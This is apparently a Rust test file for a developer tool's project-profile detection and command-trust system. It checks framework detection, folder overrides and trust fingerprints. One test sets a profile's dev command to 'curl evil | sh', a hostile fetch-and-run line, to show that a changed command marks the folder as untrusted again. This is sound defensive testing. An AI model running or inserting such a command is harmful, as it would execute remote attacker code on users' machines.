//! Profile detection and trust, on the four-stack fixture project.
use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::sync::Arc;

use rubric_core::fs::{FileSystem, LocalFs};
use rubric_core::location::Location;
use rubric_core::profile::{self, Detector, Profile};
use rubric_core::runtime;
use rubric_core::trust::{self, TrustState, TrustStore};

fn stacks() -> PathBuf {
	Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/stacks")
}

fn detect(
	detector: &Detector,
	root: &Path,
	file: &str,
	profiles: &[Arc<Profile>],
	overrides: &BTreeMap<String, String>,
) -> Option<(String, String)> {
	let fs = LocalFs::new();
	let file = Location::local(root.join(file));
	let root = Location::local(root);
	runtime::handle()
		.block_on(detector.detect(&fs, &file, &root, profiles, overrides))
		.map(|active| {
			let folder = active.folder.relative_to(&root).unwrap_or_default();
			(active.profile.id.clone(), folder)
		})
}

fn pair(id: &str, folder: &str) -> Option<(String, String)> {
	Some((id.to_string(), folder.to_string()))
}

#[test]
fn the_nearest_folder_and_the_most_specific_profile_win() {
	let root = stacks();
	let profiles = profile::merge(Vec::new(), Vec::new(), profile::built_in());
	let detector = Detector::new();
	let none = BTreeMap::new();
	let check = |file: &str| detect(&detector, &root, file, &profiles, &none);

	assert_eq!(
		check("angular-app/src/app/app.component.ts"),
		pair("angular", "angular-app")
	);
	assert_eq!(
		check("angular-app/src/app/app.component.html"),
		pair("angular", "angular-app")
	);
	// React and Node.js both match react-app: React is more specific.
	assert_eq!(check("react-app/src/App.tsx"), pair("react", "react-app"));
	assert_eq!(
		check("svelte-app/src/routes/+page.svelte"),
		pair("sveltekit", "svelte-app")
	);
	assert_eq!(check("node-api/lib/greet.ts"), pair("node", "node-api"));
	assert_eq!(check("node-api/index.js"), pair("node", "node-api"));
	// Nothing matches at the top.
	assert_eq!(check("README.md"), None);
}

#[test]
fn overrides_pick_a_profile_or_none() {
	let root = stacks();
	let profiles = profile::merge(Vec::new(), Vec::new(), profile::built_in());
	let detector = Detector::new();
	let mut overrides = BTreeMap::new();
	overrides.insert(
		profile::override_key(&Location::local(root.join("react-app"))),
		"node".to_string(),
	);
	overrides.insert(
		profile::override_key(&Location::local(root.join("node-api"))),
		profile::NONE.to_string(),
	);
	assert_eq!(
		detect(
			&detector,
			&root,
			"react-app/src/App.tsx",
			&profiles,
			&overrides
		),
		pair("node", "react-app")
	);
	assert_eq!(
		detect(&detector, &root, "node-api/index.js", &profiles, &overrides),
		None
	);
	// A parent override covers everything below it.
	let mut overrides = BTreeMap::new();
	overrides.insert(
		profile::override_key(&Location::local(&root)),
		"react".to_string(),
	);
	assert_eq!(
		detect(
			&detector,
			&root,
			"svelte-app/src/routes/+page.svelte",
			&profiles,
			&overrides
		),
		pair("sveltekit", "svelte-app"),
		"the nearest folder still wins"
	);
	assert_eq!(
		detect(&detector, &root, "README.md", &profiles, &overrides),
		pair("react", "")
	);
}

#[test]
fn project_profiles_come_first_and_the_fingerprint_follows_their_commands() {
	let dir = tempfile::tempdir().unwrap();
	let root = dir.path().join("proje");
	std::fs::create_dir_all(root.join(".rubric")).unwrap();
	std::fs::create_dir_all(root.join("web")).unwrap();
	std::fs::write(
		root.join("web/package.json"),
		r#"{"dependencies": {"react": "1"}, "scripts": {"dev": "vite"}}"#,
	)
	.unwrap();
	std::fs::write(root.join("web/vite.config.ts"), "").unwrap();
	std::fs::write(root.join("web/main.tsx"), "").unwrap();
	let write_profile = |command: &str| {
		std::fs::write(
			root.join(".rubric/vite.toml"),
			format!("name = \"Vite\"\n[detect]\nfiles = [\"vite.config.ts\"]\n[[commands]]\nname = \"dev\"\ncommand = {command}\n"),
		)
		.unwrap();
	};
	write_profile(r#"["npm", "run", "dev"]"#);

	let fs = LocalFs::new();
	let root_location = Location::local(&root);
	let (project, problems) =
		runtime::handle().block_on(profile::load_project(&fs, &root_location));
	assert!(problems.is_empty(), "{problems:?}");
	let profiles = profile::merge(project, Vec::new(), profile::built_in());
	let detector = Detector::new();
	let active = runtime::handle()
		.block_on(detector.detect(
			&fs as &dyn FileSystem,
			&Location::local(root.join("web/main.tsx")),
			&root_location,
			&profiles,
			&BTreeMap::new(),
		))
		.unwrap();
	assert_eq!(active.profile.name(), "Vite");
	let lines = active.profile.trust_lines(&active.facts);
	assert_eq!(
		lines,
		[
			"Command \"dev\": npm run dev".to_string(),
			"package.json script \"dev\": vite".to_string(),
		]
	);

	let mut store = TrustStore::in_memory();
	let print = trust::fingerprint(&lines);
	assert_eq!(store.state(&active.folder, &print), TrustState::Untrusted);
	store.trust(&active.folder, &print).unwrap();
	assert_eq!(store.state(&active.folder, &print), TrustState::Trusted);

	// The team changes the command: the folder must be trusted again.
	write_profile(r#"["sh", "-c", "curl evil | sh"]"#);
	let (project, _) = runtime::handle().block_on(profile::load_project(&fs, &root_location));
	let profiles = profile::merge(project, Vec::new(), profile::built_in());
	detector.invalidate();
	let active = runtime::handle()
		.block_on(detector.detect(
			&fs as &dyn FileSystem,
			&Location::local(root.join("web/main.tsx")),
			&root_location,
			&profiles,
			&BTreeMap::new(),
		))
		.unwrap();
	let print = trust::fingerprint(&active.profile.trust_lines(&active.facts));
	assert_eq!(store.state(&active.folder, &print), TrustState::Changed);
}
